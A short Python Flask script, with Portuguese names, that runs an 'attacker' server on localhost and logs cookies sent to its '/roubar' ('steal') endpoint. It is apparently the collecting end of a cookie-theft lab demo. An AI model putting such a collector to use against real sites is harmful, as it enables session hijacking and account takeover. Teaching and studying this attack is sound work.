from flask import Flask, request

aplicacao_atacante = Flask(__name__)

@aplicacao_atacante.route("/roubar")
def receber_cookie_roubado():
    cookie_roubado = request.args.get("cookie")

    print(f"[ATACANTE] Cookie roubado: {cookie_roubado}")

    return "ok"

if __name__ == "__main__":
    aplicacao_atacante.run(host="127.0.0.1", port=6001, debug=True)